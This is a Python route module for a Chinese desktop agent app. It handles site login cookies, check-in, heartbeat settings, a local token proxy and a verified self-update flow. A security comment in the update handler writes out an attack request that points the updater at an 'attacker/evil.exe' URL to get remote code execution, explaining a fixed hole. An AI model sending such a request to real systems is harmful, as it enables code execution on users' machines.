# -*- coding: utf-8 -*-
"""朱峰智能体登录、签到、更新和心跳相关路由（自 4.2.1 移植，方法体未改动）。"""

def _dbg(where, e):
    """受控调试钩子【吞异常治理 2026-12-02 bravo】：默认 no-op（行为等价 pass）；
    设 ZF_DEBUG=1 时打印被吞掉的异常，供排查。不引入日志洪水。
    【吞异常治理 2026-12-06 charlie】logging 自带 handler 异常隔离（不向调用方抛），
    去 try 直调。【拷贝同步 2026-12-07 delta】全路由 72 份受控钩子对齐唯一真源 _shared.py。"""
    import os
    if os.environ.get("ZF_DEBUG"):
        log.info(f"[zf-dbg] {where}: {type(e).__name__}: {e}")

from routes._shared import *
from routes.zf3d_login import Zf3dLoginMixin
from routes.zf3d_relay import Zf3dRelayMixin
import logging
from util_log import get_logger

log = get_logger('zf3d')

# 端口集中配置：统一走 config.get_ai_proxy_port()（与代理实际监听同源，杜绝双源分叉）
def _load_zf_proxy_port():
    try:
        from config import get_ai_proxy_port
        return get_ai_proxy_port()
    except Exception:
        return 8634

_ZF_PROXY_PORT = _load_zf_proxy_port()


# =====================================================================
# 升级链路全局状态机（2026-12-06 bravo 接线攻坚）
# 世界级UX两步走契约（与 alpha 前端车道共识）：
#   POST /api/do-update {"install":false} → 仅后台下载+四重校验，绝不启动安装包
#     （就绪后 installer_ready=true，前端提示「安装包已就绪，是否安装」）
#   POST /api/do-update {"install":true}  → 用户拍板安装：直接启动已就绪包，零重复下载
#   install 键缺省 → 兼容旧前端：下载+校验+自动启动一条龙（原方案B语义）
#   GET /api/update-status 透传 manual_phase/percent/installer_ready/installer_path
# 安全语义不变：download_url 永不信客户端；官方多源+域名白名单（issue #22）+出域闸
# （fix3#P0-11-05）+PE魔数+Authenticode签名（P0#12）四重校验全数保留。
# =====================================================================
import threading as _upd_threading
import time as _upd_time

_UPDATE_STATE = {
    'phase': 'idle',            # idle/downloading/ready/installing/error
    'percent': 0,               # 下载进度 0~100（有 Content-Length 精确，否则按 MB 跳动）
    'installer_ready': False,   # 下载+校验完成，等待用户确认安装
    'installer_path': None,
    'error': None,
    'started_at': None,
    'finished_at': None,
}
_UPDATE_LOCK = _upd_threading.Lock()


class Zf3dRoutesMixin(Zf3dLoginMixin, Zf3dRelayMixin):
    """朱峰智能体及相关系统路由。"""

    # ===== 双端同步按钮：电脑端检测/拉取云端手机消息 =====

    def _handle_zf3d_remote_sync(self, qs):
        """GET /api/zf3d/remote_sync?pull=1 — 检测云端手机消息是否比本地新，pull=1 时拉回合并。"""
        try:
            self.send_response(200)
            self.send_header('Content-Type', 'application/json; charset=utf-8')
            self.send_header('Cache-Control', 'no-store')
            self.end_headers()
            import zf3d_commands as zc
            # 先轻量探测：拉云端会话列表，与本地 remote_ 会话消息数比对
            api_key = zc._get_api_key()
            machine_id = zc._get_machine_id()
            if not api_key or not machine_id:
                self.wfile.write(json.dumps({'ok': False, 'err': 'not_logged_in'}).encode('utf-8'))
                return
            url = zc.ZF3D_WEBSITE + '/api/agent_api.asp?key=%s&a=chat_sessions' % (
                __import__('urllib.parse', fromlist=['x']).quote(api_key),)
            resp = zc._http_post(url, {'machine_id': machine_id})
            sessions = resp.get('sessions') or []
            stale = False
            from db import get_db
            c = get_db()
            if True:
                for s in sessions:
                    cloud_sid = str(s.get('session_id') or '').strip()
                    if not cloud_sid or cloud_sid == '0':
                        continue
                    local_sid = 'remote_' + cloud_sid
                    row = c.execute("SELECT COUNT(*) FROM chat_history WHERE session_id=?", (local_sid,)).fetchone()
                    cloud_n = int(s.get('msg_count') or s.get('count') or 0)
                    # 【加固】云端有会话但本地无 remote_ 镜像 → 一定视为待同步，
                    # 防止云端 msg_count 与本地计数口径不一致时误判为「已同步」
                    if row[0] == 0 and cloud_n > 0:
                        stale = True
                        break
                    if cloud_n > row[0]:
                        stale = True
                        break
            pulled = 0
            if stale and (qs.get('pull') or ['0'])[0] == '1':
                r = zc.pull_remote_chats()
                pulled = r.get('pulled', 0)
            self.wfile.write(json.dumps({'ok': True, 'stale': stale, 'pulled': pulled},
                                        ensure_ascii=False).encode('utf-8'))
        except Exception as e:
            try:
                self.send_response(500)
                self.send_header('Content-Type', 'application/json; charset=utf-8')
                self.end_headers()
                self.wfile.write(json.dumps({'ok': False, 'err': str(e)}).encode('utf-8'))
            except Exception as e:  # 吞异常治理 2026-12-02 bravo
                _dbg("server/routes/mixin_zf3d.py:L76", e)  # 受控钩子(ZF_DEBUG默认no-op) 【吞异常治理 2026-12-02 bravo】

        # ===== 朱峰智能体登录/签到/状态 =====

    def _zf3d_get_cookies(self):
        """从数据库读取保存的朱峰智能体 cookies"""
        try:
            # F2 读锁分离：纯 SELECT 不再排队全局 _db_lock
            row = db_read("SELECT value FROM app_data WHERE category='zf3d' AND key='cookies'", fetch='one')
            if row:
                return json.loads(row['value'])
            return {}
        except Exception as e:
            log.info(f'[zf3d] get_cookies error: {e}')
            return {}

    def _zf3d_save_cookies(self, cookie_dict):
        """保存 cookies 到数据库"""
        conn = None
        try:
            now_ms = int(time.time() * 1000)
            cookie_json = json.dumps(cookie_dict, ensure_ascii=False)
            with _db_lock:
                conn = get_db()
                cur = conn.cursor()
                cur.execute(
                    "INSERT INTO app_data (category, key, value, created_at, updated_at) VALUES ('zf3d', 'cookies', ?, ?, ?) "
                    "ON CONFLICT(category, key) DO UPDATE SET value=excluded.value, updated_at=excluded.updated_at",
                    (cookie_json, now_ms, now_ms)
                )
                conn.commit()
                conn.close()
                conn = None
        except Exception as e:
            log.info(f'[zf3d] save_cookies error: {e}')
            if conn:
                try:
                    conn.close()
                except Exception:
                    logging.debug("swallow", exc_info=True)
    def _zf3d_cookie_header(self, cookies):
        """将 cookie dict 转换为 Cookie 请求头字符串"""
        if not cookies:
            return ''
        parts = []
        for k, v in cookies.items():
            parts.append(f'{k}={v}')
        return '; '.join(parts)

    def _zf3d_extract_cookies(self, resp, existing_cookies):
        """从 HTTP 响应中提取 Set-Cookie 并合并到现有 cookies"""
        cookies = dict(existing_cookies)
        for header in resp.headers.get_all('Set-Cookie') or []:
            cookie_part = header.split(';')[0].strip()
            if '=' in cookie_part:
                k, v = cookie_part.split('=', 1)
                cookies[k.strip()] = v.strip()
        return cookies



    def _handle_zf3d_checkin(self):
        """POST /api/zf3d/checkin - 朱峰智能体签到"""
        import urllib.parse as up
        try:
            cookies = self._zf3d_get_cookies()
            if not cookies:
                self._send_json({'ok': False, 'error': '请先登录朱峰智能体'})
                return

            checkin_url = 'https://www.zf3d.com/api/user.asp'
            post_data = up.urlencode({'a': 'checkin'}).encode('utf-8')

            req = urllib.request.Request(checkin_url, data=post_data, method='POST')
            req.add_header('Content-Type', 'application/x-www-form-urlencoded')
            req.add_header('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
            req.add_header('Referer', 'https://www.zf3d.com/')
            cookie_str = self._zf3d_cookie_header(cookies)
            if cookie_str:
                req.add_header('Cookie', cookie_str)

            # [SSL 2026-11-02] 改走 _shared._SSL_CTX 统一证书校验（含 ssl_verify 开关），不再硬编码禁验
            resp = _urlopen_retry(req, timeout=30, tag='Zf3dCheckin')
            resp_body = resp.read().decode('utf-8', errors='replace')

            new_cookies = self._zf3d_extract_cookies(resp, cookies)
            self._zf3d_save_cookies(new_cookies)

            try:
                resp_data = json.loads(resp_body)
            except json.JSONDecodeError:
                resp_data = {'raw': resp_body}

            # 智能判断成功：兼容 success / code:0 / status:ok / msg含成功字样
            is_ok = resp_data.get('success', False)
            if not is_ok and resp_data.get('code') in (0, 200, '0', '200'):
                is_ok = True
            if not is_ok and resp_data.get('status') in ('ok', 'success', 0, '0'):
                is_ok = True
            if not is_ok and isinstance(resp_data.get('msg'), str):
                m = resp_data['msg']
                if any(k in m for k in ['成功', '已签到', '已领取', '签到成功']):
                    is_ok = True
            if not is_ok and isinstance(resp_data.get('message'), str):
                m = resp_data['message']
                if any(k in m for k in ['成功', '已签到', '已领取', '签到成功']):
                    is_ok = True
            # 检查 data 嵌套层
            if not is_ok and isinstance(resp_data.get('data'), dict):
                inner = resp_data['data']
                if inner.get('success') or inner.get('code') in (0, 200, '0', '200'):
                    is_ok = True
            self._send_json({'ok': is_ok, 'data': resp_data})

        except urllib.error.HTTPError as e:
            err_body = e.read().decode('utf-8', errors='replace')
            log.info(f'[zf3d] checkin HTTP {e.code}: {err_body[:500]}')
            self._send_json({'ok': False, 'error': f'服务器返回 {e.code}', 'data': None})
        except urllib.error.URLError as e:
            log.info(f'[zf3d] checkin URL error: {e}')
            self._send_json({'ok': False, 'error': f'连接失败: {e.reason}', 'data': None})
        except Exception as e:
            log.info(f'[zf3d] checkin exception: {e}')
            traceback.print_exc()
            self._send_json({'ok': False, 'error': str(e), 'data': None})

    def _handle_zf3d_status(self):
        """GET/POST /api/zf3d/status - 查询朱峰智能体登录状态和签到情况"""
        try:
            cookies = self._zf3d_get_cookies()
            username = ''

            try:
                # F2 读锁分离：纯 SELECT 不再排队全局 _db_lock
                row = db_read("SELECT value FROM app_data WHERE category='zf3d' AND key='username'", fetch='one')
                if row:
                    username = row['value']
            except Exception as e:
                logging.warning(f"[zf3d] read username from db failed: {e}")
            logged_in = bool(cookies) and bool(username)

            checkin_info = None
            if logged_in:
                try:
                    status_url = 'https://www.zf3d.com/api/user.asp?a=checkin_status'
                    req = urllib.request.Request(status_url, method='GET')
                    req.add_header('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
                    req.add_header('Referer', 'https://www.zf3d.com/')
                    cookie_str = self._zf3d_cookie_header(cookies)
                    if cookie_str:
                        req.add_header('Cookie', cookie_str)

                    # [SSL 2026-11-02] 改走 _shared._SSL_CTX 统一证书校验（含 ssl_verify 开关），不再硬编码禁验
                    resp = _urlopen_retry(req, timeout=15, tag='Zf3dStatus')
                    resp_body = resp.read().decode('utf-8', errors='replace')

                    new_cookies = self._zf3d_extract_cookies(resp, cookies)
                    self._zf3d_save_cookies(new_cookies)

                    try:
                        checkin_info = json.loads(resp_body)
                    except json.JSONDecodeError:
                        checkin_info = None
                except Exception as e:
                    log.info(f'[zf3d] status check error: {e}')

            self._send_json({
                'ok': True,
                'logged_in': logged_in,
                'username': username,
                'checkin': checkin_info
            })

        except Exception as e:
            log.info(f'[zf3d] status exception: {e}')
            self._send_json({'ok': False, 'error': str(e)})


    def _handle_zf3d_site_config(self):
        """GET/POST /api/zf3d/site-config - 获取网站配置（logo等），从数据库读取"""
        try:
            logo_url = ''
            # F2 读锁分离：纯 SELECT 不再排队全局 _db_lock
            row = db_read("SELECT value FROM app_data WHERE category='zf3d' AND key='site_config'", fetch='one')
            if row:
                try:
                    cfg = json.loads(row['value'])
                    logo_url = cfg.get('logo_url', '')
                except Exception: logging.debug("swallow", exc_info=True)
            if not logo_url:
                logo_url = 'https://www.zf3d.com/assets/images/logo-transparent.png'
            self._send_json({'ok': True, 'logo_url': logo_url})
        except Exception as e:
            log.info(f'[zf3d] site_config error: {e}')
            self._send_json({'ok': True, 'logo_url': 'https://www.zf3d.com/assets/images/logo-transparent.png'})

    def _handle_zf3d_logo_img(self):
        """GET /api/zf3d/logo-img - 代理获取外部 logo 图片，避免 CORS 问题"""
        try:
            logo_url = ''
            # F2 读锁分离：纯 SELECT 不再排队全局 _db_lock
            row = db_read("SELECT value FROM app_data WHERE category='zf3d' AND key='site_config'", fetch='one')
            if row:
                try:
                    cfg = json.loads(row['value'])
                    logo_url = cfg.get('logo_url', '')
                except Exception: logging.debug("swallow", exc_info=True)
            if not logo_url:
                logo_url = 'https://www.zf3d.com/assets/images/logo-transparent.png'
            # 代理请求外部图片
            req = urllib.request.Request(logo_url, headers={
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            })
            with _urlopen_retry(req, timeout=10, attempts=3, tag='Zf3dLogo') as resp:
                img_data = resp.read()
                content_type = resp.headers.get('Content-Type', 'image/png')
            self.send_response(200)
            self.send_header('Content-Type', content_type)
            self.send_header('Cache-Control', 'public, max-age=3600')
            self.send_header('Content-Length', str(len(img_data)))
            self.end_headers()
            self.wfile.write(img_data)
        except Exception as e:
            log.info(f'[zf3d] logo-img proxy error: {e}')
            # 代理失败时返回本地 logo 图片
            local_logo = os.path.join(PUBLIC_DIR, 'assets', 'logo-transparent.png')
            if os.path.exists(local_logo):
                with open(local_logo, 'rb') as f:
                    img_data = f.read()
                self.send_response(200)
                self.send_header('Content-Type', 'image/png')
                self.send_header('Cache-Control', 'public, max-age=300')
                self.send_header('Content-Length', str(len(img_data)))
                self.end_headers()
                self.wfile.write(img_data)
            else:
                self.send_error(404, 'Logo not found')

    def _handle_update_status(self):
        """GET /api/update-status - 自动更新状态（前端轮询；首次调用会拉起守护线程）

        2026-12-06 bravo：合并手动升级状态机（两步走契约）——
        manual_phase: idle/downloading/ready/installing/error；percent: 下载进度；
        installer_ready/installer_path: 安装包就绪态。前端据此渲染
        「检测→下载中x%→安装包就绪→用户确认安装」全流程。
        """
        try:
            from update_checker import start_auto_update
            state = start_auto_update()  # 幂等：已启动则只返回状态
            with _UPDATE_LOCK:
                manual = dict(_UPDATE_STATE)
            self._send_json({'success': True, **state,
                             'manual_phase': manual.get('phase', 'idle'),
                             'percent': manual.get('percent', 0),
                             'installer_ready': bool(manual.get('installer_ready')),
                             'installer_path': manual.get('installer_path'),
                             'manual_error': manual.get('error')})
        except Exception as e:
            self._send_json({'success': False, 'error': str(e)})

    def _handle_check_update(self):
        """POST /api/check-update - 检查是否有新版本"""
        try:
            from update_checker import UpdateChecker
            import json as _json
            config_path = os.path.join(BASE_DIR, 'private', 'config.json')
            config = {}
            if os.path.exists(config_path):
                with open(config_path, 'r', encoding='utf-8-sig') as f:
                    config = _json.load(f)
            config['project_root'] = BASE_DIR
            checker = UpdateChecker(config)
            result = checker.check_update(force=True)
            self._send_json(result)
        except Exception as e:
            self._send_json({'has_update': False, 'error': str(e)})

    def _handle_do_update(self, data):
        """POST /api/do-update - 执行更新（2026-12-06 两步走：install=false 只下载校验不启动；install=true 启动就绪包；缺省兼容旧一条龙）"""
        try:
            install_flag = data.get('install')
            # ---- install=true：用户确认安装已就绪的安装包（零重复下载，不重查不重下）----
            if install_flag is True:
                with _UPDATE_LOCK:
                    ready = bool(_UPDATE_STATE.get('installer_ready'))
                    ipath = _UPDATE_STATE.get('installer_path')
                if not ready or not ipath or not os.path.exists(ipath):
                    self._send_json({'success': False, 'error': '安装包尚未就绪，请先等待下载完成（installer_ready）'})
                    return
                with _UPDATE_LOCK:
                    _UPDATE_STATE['phase'] = 'installing'
                try:
                    os.startfile(ipath)
                    log.info(f'[do-update] 用户确认安装，已启动安装程序: {ipath}')
                    with _UPDATE_LOCK:
                        _UPDATE_STATE.update(phase='idle', percent=100, installer_ready=False,
                                             installer_path=ipath, finished_at=_upd_time.time())
                    self._send_json({'success': True, 'phase': 'installing',
                                     'message': '安装程序已启动，请按安装器提示完成升级（覆盖安装不丢 private/ 隐私数据）'})
                except (OSError, _sp.SubprocessError) as _le:
                    with _UPDATE_LOCK:
                        _UPDATE_STATE.update(phase='error', error=str(_le))
                    self._send_json({'success': False, 'error': f'启动安装程序失败: {_le}'})
                return
            from update_checker import UpdateChecker
            import json as _json
            config_path = os.path.join(BASE_DIR, 'private', 'config.json')
            config = {}
            if os.path.exists(config_path):
                with open(config_path, 'r', encoding='utf-8-sig') as f:
                    config = _json.load(f)
            config['project_root'] = BASE_DIR
            checker = UpdateChecker(config)
            # 安全修复（对应 GitHub issue #22）：请求体里的 download_url 一律不信任——
            # 任何人可 POST /api/do-update {"download_url":"http://attacker/evil.exe"}
            # 触发服务端下载并 os.startfile 执行 → RCE。
            # 改为：强制走 UpdateChecker 多源（OSS/自建/Gitee/GitHub）获取官方地址，
            # 且最终 URL 必须通过域名白名单校验（_is_allowed_update_url）。
            if data.get('download_url'):
                log.info('[do-update] 安全拦截：请求体携带 download_url 已被忽略（不接受客户端指定下载源）')
            result = checker.check_update(force=True)
            download_url = result.get('download_url', '')
            # 【2026-12-06 bravo v2】多候选降级下载链：从 changelog 提取全部官方 https 直链
            # （.exe/.zip），逐条过白名单；官方 CDN 优先（国内快）→ GitHub 附件 → 原 download_url 兜底。
            # 实测环境：Gitee 附件 100MB 超限退化为源码 zip、GitHub 附件可能 404、CDN 链路可变——
            # 单一 URL 一挂全挂；逐候选尝试 + 魔数校验（exe=MZ / zip=PK，反爬 HTML 页直接判废）
            # + 信任链（sha256 公布哈希 / Authenticode）才扛得住真实世界，不引入任何绕过面。
            import re as _re
            _changelog = result.get('changelog') or ''
            _candidates = []
            for _line in _changelog.splitlines():
                for _cand in _re.findall(r'https://[^\s（）()】]+', _line):
                    _cand = _cand.rstrip('.,;，。')
                    if _cand not in _candidates and self._is_allowed_update_url(_cand, checker):
                        _candidates.append(_cand)
            _candidates.sort(key=lambda u: 0 if '.zf3d.com' in u else (1 if 'aliyuncs.com' in u else 2))
            if download_url and download_url not in _candidates:
                _candidates.append(download_url)  # 兜底候选：魔数+信任链会拦住非安装包内容
            log.info(f'[do-update] 下载候选链({len(_candidates)}): {[u[:72] for u in _candidates]}')
            if not download_url:
                self._send_json({'success': False, 'error': '无法获取安装包下载地址'})
                return
            if not self._is_allowed_update_url(download_url, checker):
                log.info(f'[do-update] 安全拦截：下载地址不在白名单内: {download_url}')
                self._send_json({'success': False, 'error': '下载地址不在更新源白名单内，已拒绝'})
                return
            # 方案B/两步走：后台线程下载安装包；立即响应前端（install=false 只下载校验不启动）
            import tempfile, threading, urllib.request

            with _UPDATE_LOCK:
                _UPDATE_STATE.update(phase='downloading', percent=0, error=None, installer_ready=False,
                                     installer_path=None, started_at=_upd_time.time(), finished_at=None)
            if install_flag is False:
                _msg = '正在后台下载新版安装包（仅下载+校验，完成后提示确认安装）'
            else:
                _msg = '正在后台下载新版安装包，下载完成后将自动弹出安装程序'
            self._send_json({'success': True, 'phase': 'downloading', 'message': _msg})

            def _download_and_launch():
                installer_path = os.path.join(tempfile.gettempdir(), 'ZF-Agent-Setup-latest.exe')
                try:
                    # 【2026-12-06 bravo v2】多候选逐源尝试：每候选先过出域闸（fail-closed），
                    # 传输用 requests（certifi 证书链 + 自动跟随重定向/携带 Cookie——实测版本检查
                    # 链路 SSL 通过而裸 urlopen CERTIFICATE_VERIFY_FAILED、Gitee 302 链需 Cookie）。
                    # 逐候选魔数校验（exe=MZ / zip=PK，反爬 HTML 页判废换源）+ 体积≥1MB。
                    import requests as _rq
                    _last_err = None
                    _got = False
                    for _cu in _candidates:
                        try:
                            from egress_gate import check as _egc2
                        except ImportError:
                            _egc2 = None
                        if _egc2 is not None:
                            try:
                                _eg2 = _egc2('updater', 'outbound', _cu, actor='mixin_zf3d')
                                _blk2 = (_eg2.get('decision') == 'block')
                            except (AttributeError, KeyError, TypeError, OSError):
                                _blk2 = True  # 闸异常 fail-closed
                            if _blk2:
                                log.error('[do-update] 出域闸拦截候选源: %s' % _cu[:80])
                                continue
                        try:
                            log.info(f'[do-update] 尝试候选源: {_cu[:100]}')
                            with _rq.get(_cu, stream=True, timeout=(15, 1800),
                                         headers={'User-Agent': 'ZF-Agent-Updater'},
                                         allow_redirects=True) as _resp:
                                if _resp.status_code != 200:
                                    raise RuntimeError('HTTP %s' % _resp.status_code)
                                _total = int(_resp.headers.get('Content-Length') or 0)
                                _done = 0
                                with _UPDATE_LOCK:
                                    _UPDATE_STATE.update(phase='downloading', percent=0, error=None,
                                                         started_at=_upd_time.time())
                                with open(installer_path, 'wb') as f:
                                    for chunk in _resp.iter_content(chunk_size=256 * 1024):
                                        if not chunk:
                                            break
                                        f.write(chunk)
                                        _done += len(chunk)
                                        _pct = int(_done * 100 / _total) if _total > 0 else min(99, _done // (1024 * 1024))
                                        with _UPDATE_LOCK:
                                            _UPDATE_STATE['percent'] = max(_UPDATE_STATE.get('percent', 0), _pct)
                            with open(installer_path, 'rb') as _vf:
                                _head = _vf.read(2)
                            _low = _cu.lower()
                            _want = b'MZ' if _low.endswith('.exe') else (b'PK' if _low.endswith('.zip') else None)
                            if _want is not None and _head != _want:
                                raise RuntimeError('内容魔数不符 head=%r（反爬页/源码页）' % _head)
                            if os.path.getsize(installer_path) < 1024 * 1024:
                                raise RuntimeError('体积过小(<1MB)')
                            _got = True
                            log.info(f'[do-update] 候选源下载+校验通过: {_cu[:100]}')
                            break
                        except (OSError, ValueError, RuntimeError, _sp.SubprocessError) as _ce:
                            _last_err = _ce
                            log.error(f'[do-update] 候选源失败({_ce}): {_cu[:100]}')
                            try:
                                os.remove(installer_path)
                            except OSError:
                                pass
                    if not _got:
                        raise RuntimeError(f'全部官方下载源均不可达，最后错误: {_last_err}')
                    if os.path.getsize(installer_path) < 1024 * 1024:
                        log.error('[do-update] 下载的安装包异常（体积过小），已放弃')
                        with _UPDATE_LOCK:
                            _UPDATE_STATE.update(phase='error', error='安装包体积异常，已放弃')
                        return
                    # 【P0#12 修复 2026-12-04】执行前校验：PE 魔数 + Authenticode 数字签名。
                    # 原 os.startfile 直接执行未校验下载体（供应链劫持面）。校验不过即删除放弃。
                    with open(installer_path, 'rb') as _pf:
                        if _pf.read(2) != b'MZ':
                            log.error('[do-update] 下载体非可执行安装包（缺 PE 头），已删除并放弃')
                            try:
                                os.remove(installer_path)
                            except OSError:
                                pass
                            return
                    # 【2026-12-06 bravo】双轨信任链：(a) sha256 与 changelog 公布的官方哈希一致 → 放行（覆盖官方未签名安装包）；
                    # (b) 哈希不匹配/未公布 → 要求 Authenticode 签名 Valid。双轨皆败 → 删除放弃（fail-closed 不放宽）。
                    import re as _re
                    import hashlib as _hl
                    _sha_ok = False
                    _m_sha = _re.search(r'SHA256[:：]?\s*([A-Fa-f0-9]{64})', _changelog or '', _re.I)
                    if _m_sha:
                        _h = _hl.sha256()
                        with open(installer_path, 'rb') as _hf:
                            for _blk in iter(lambda: _hf.read(1024 * 1024), b''):
                                _h.update(_blk)
                        _sha_ok = (_h.hexdigest().upper() == _m_sha.group(1).upper())
                        if _sha_ok:
                            log.info('[do-update] sha256 与官方公布哈希一致，信任链通过')
                    if not _sha_ok:
                        try:
                            import subprocess as _sp
                            _sig = _sp.run(
                                ['powershell', '-NoProfile', '-Command',
                                 '(Get-AuthenticodeSignature -LiteralPath \"%s\").Status' % installer_path],
                                capture_output=True, text=True, timeout=60, creationflags=subprocess.CREATE_NO_WINDOW)
                            _st = (_sig.stdout or '').strip()
                        except (OSError, _sp.SubprocessError) as _se:
                            log.error('[do-update] 签名校验流程异常(%s)，按校验失败处理（fail-closed）' % _se)
                            _st = 'VerificationError'
                        if _st != 'Valid':
                            log.error('[do-update] 信任链失败：哈希不匹配且签名无效(Status=%s)，已删除并放弃，不执行' % _st)
                            try:
                                os.remove(installer_path)
                            except OSError:
                                pass
                            with _UPDATE_LOCK:
                                _UPDATE_STATE.update(phase='error', error='信任链失败：哈希不匹配且签名无效(Status=%s)' % _st)
                            return
                    # 两步走分叉：install=false → 校验就绪不启动，置 installer_ready 等用户确认；
                    # 缺省（旧前端兼容）→ 原一条龙直接启动安装程序
                    if install_flag is False:
                        with _UPDATE_LOCK:
                            _UPDATE_STATE.update(phase='ready', percent=100, installer_ready=True,
                                                 installer_path=installer_path, finished_at=_upd_time.time())
                        log.info(f'[do-update] 安装包已下载并通过校验，等待用户确认安装: {installer_path}')
                    else:
                        # 启动安装程序（用户按提示下一步即可；覆盖安装不丢 private/ 隐私数据）
                        os.startfile(installer_path)
                        log.info(f'[do-update] 安装包已下载并启动: {installer_path}')
                        with _UPDATE_LOCK:
                            _UPDATE_STATE.update(phase='idle', percent=100, installer_ready=False,
                                                 finished_at=_upd_time.time())
                except Exception as e2:
                    log.error(f'[do-update] 下载/启动安装包失败: {e2}')
                    with _UPDATE_LOCK:
                        _UPDATE_STATE.update(phase='error', error=str(e2))

            threading.Thread(target=_download_and_launch, daemon=True).start()
            # 响应已在上文提前发送（状态置位+install 语义消息）；此处只拉起线程，禁止二次 _send_json
        except Exception as e:
            self._send_json({'success': False, 'error': str(e)})

    @staticmethod
    def _is_allowed_update_url(url, checker):
        """更新下载地址域名白名单：只允许官方更新源（OSS/GitHub/Gitee 及 config 中配置的自建源）"""
        from urllib.parse import urlparse
        try:
            host = (urlparse(url).hostname or '').lower()
        except Exception:
            return False
        if not host:
            return False
        allowed_hosts = {
            'zf3d-img.oss-cn-guangzhou.aliyuncs.com',  # 官方 OSS 更新源
            'img.zf3d.com',  # 官方 CDN 安装包直链（changelog 中的 https://img.zf3d.com/agent/release/*.exe）
            'github.com', 'objects.githubusercontent.com', 'codeload.github.com',
            'gitee.com', 'gitee.cn', 'lfs.gitee.cn',
        }
        if host in allowed_hosts:
            return True
        # 自建更新源：以 config.update.backup_server / oss_base 的 host 为准
        for base in (getattr(checker, 'backup_server', ''), getattr(checker, 'oss_base', '')):
            if base:
                try:
                    if (urlparse(base).hostname or '').lower() == host:
                        return True
                except Exception as e:  # 吞异常治理 2026-12-02 bravo
                    _dbg("server/routes/mixin_zf3d.py:L421", e)  # 受控钩子(ZF_DEBUG默认no-op) 【吞异常治理 2026-12-02 bravo】
        # 本机自建源放行
        if host in ('localhost', '127.0.0.1') or host.endswith('.local'):
            return True
        return False

    def _handle_zf3d_heartbeat_config(self):
        """POST /api/zf3d/heartbeat-config - 保存心跳API Key配置 + 独立开关（issue#83②）"""
        try:
            body = self._read_body()
            api_key = body.get('api_key', '').strip()
            # enabled: 显式传 '1'/'0'/true/false；不传则视为 '1'（保存 key 即默认允许心跳）
            enabled_raw = body.get('enabled', '1')
            enabled = '1' if str(enabled_raw).strip() in ('1', 'true', 'True', 'on') else '0'
            now_ms = int(time.time() * 1000)
            conn = None
            try:
                with _db_lock:
                    conn = get_db()
                    conn.execute(
                        "INSERT OR REPLACE INTO app_data (category, key, value, created_at) VALUES ('zf3d', 'heartbeat_api_key', ?, ?)",
                        (api_key, now_ms)
                    )
                    conn.execute(
                        "INSERT OR REPLACE INTO app_data (category, key, value, created_at) VALUES ('zf3d', 'heartbeat_enabled', ?, ?)",
                        (enabled, now_ms)
                    )
                    conn.commit()
                    conn.close()
                    conn = None
            except Exception:
                if conn:
                    try:
                        conn.close()
                    except Exception:
                        logging.debug("swallow", exc_info=True)
            # 保存后自动启动/重启心跳线程（仅当 key 非空且开关开时启动）
            try:
                from zf3d_heartbeat import start_heartbeat, stop_heartbeat
                if api_key and enabled == '1':
                    start_heartbeat()
                    msg = 'API Key 已保存，心跳线程已启动'
                else:
                    stop_heartbeat()
                    msg = '心跳已停止' if enabled != '1' else 'API Key 已清空，心跳线程已停止'
            except Exception as e2:
                log.info(f'[zf3d] heartbeat start/stop after config save: {e2}')
                msg = f'配置已保存（心跳线程启动失败: {e2}）'
            self._send_json({'ok': True, 'message': msg, 'enabled': enabled})
        except Exception as e:
            log.info(f'[zf3d] heartbeat_config error: {e}')
            self._send_json({'ok': False, 'error': str(e)})

    def _handle_zf3d_heartbeat_status(self):
        """GET/POST /api/zf3d/heartbeat-status - 查询心跳状态"""
        try:
            from zf3d_heartbeat import get_heartbeat_status
            status = get_heartbeat_status()
            self._send_json({'ok': True, 'data': status})
        except Exception as e:
            log.info(f'[zf3d] heartbeat_status error: {e}')
            self._send_json({'ok': False, 'error': str(e)})

    def _handle_zf3d_ai_token(self):
        if not self._check_origin():
            return
        """GET /api/zf3d/ai-token - 朱峰模型登录即用：根据本机 zf3d 登录态向代理幂等取会员令牌"""
        try:
            login_data = None
            try:
                # F2 读锁分离：纯 SELECT 不再排队全局 _db_lock
                row = db_read("SELECT value FROM app_data WHERE category='zf3d' AND key='login_data'", fetch='one')
                if row and row['value']:
                    login_data = json.loads(row['value'])
            except Exception as e:
                logging.debug(f"[zf3d] ai_token read login_data: {e}")
            if not login_data or not login_data.get('success'):
                self._send_json({'ok': False, 'error': 'not_login'})
                return
            uid = login_data.get('user_id') or (login_data.get('data') or {}).get('user_id')
            if uid in (None, ''):
                self._send_json({'ok': False, 'error': 'not_login'})
                return
            req = urllib.request.Request(
                f'http://127.0.0.1:{_ZF_PROXY_PORT}/internal/get_token',
                data=json.dumps({'user_id': int(uid)}).encode('utf-8'),
                method='POST')
            req.add_header('Content-Type', 'application/json')
            try:
                import zf_identity as _zfi
                _sec = _zfi.internal_secret()
                if _sec:
                    req.add_header('X-ZF-Internal', _sec)
            except Exception as e:  # 吞异常治理 2026-12-02 bravo
                _dbg("server/routes/mixin_zf3d.py:L516", e)  # 受控钩子(ZF_DEBUG默认no-op) 【吞异常治理 2026-12-02 bravo】
            try:
                resp = urllib.request.urlopen(req, timeout=10)
                data = json.loads(resp.read().decode('utf-8'))
                if data.get('token'):
                    # 【2026-11-22】附带中转线路 Key 状态：zf_models_relay 的鉴权用的是服务端
                    # heartbeat_api_key（登录时下发），与本令牌无关。前端快捷对话框据此判断
                    # "令牌取到但中转 Key 缺失" → 引导真正重新登录（登录才会重新下发 Key），
                    # 而不是拿着令牌假装开通线路，再被上游 401 打回死循环。
                    _relay_key = False
                    try:
                        from zf3d_commands import _get_api_key as _gak
                        _relay_key = bool(_gak())
                    except Exception:
                        _relay_key = False
                    self._send_json({'ok': True, 'token': data['token'], 'user_id': int(uid),
                                     'relay_key': _relay_key})
                    return
                self._send_json({'ok': False, 'error': data.get('error') or 'proxy_error'})
            except urllib.error.HTTPError as e:
                # 代理进程存活但接口返回 4xx/5xx（含鉴权/登录态失效），区别于"连不上"
                log.info(f'[zf3d] ai_token proxy HTTP {e.code}: {e}')
                self._send_json({'ok': False, 'error': f'upstream_{e.code}'})
            except Exception as e:
                log.info(f'[zf3d] ai_token proxy call: {e}')
                self._send_json({'ok': False, 'error': 'proxy_unavailable'})
        except Exception as e:
            log.info(f'[zf3d] ai_token error: {e}')
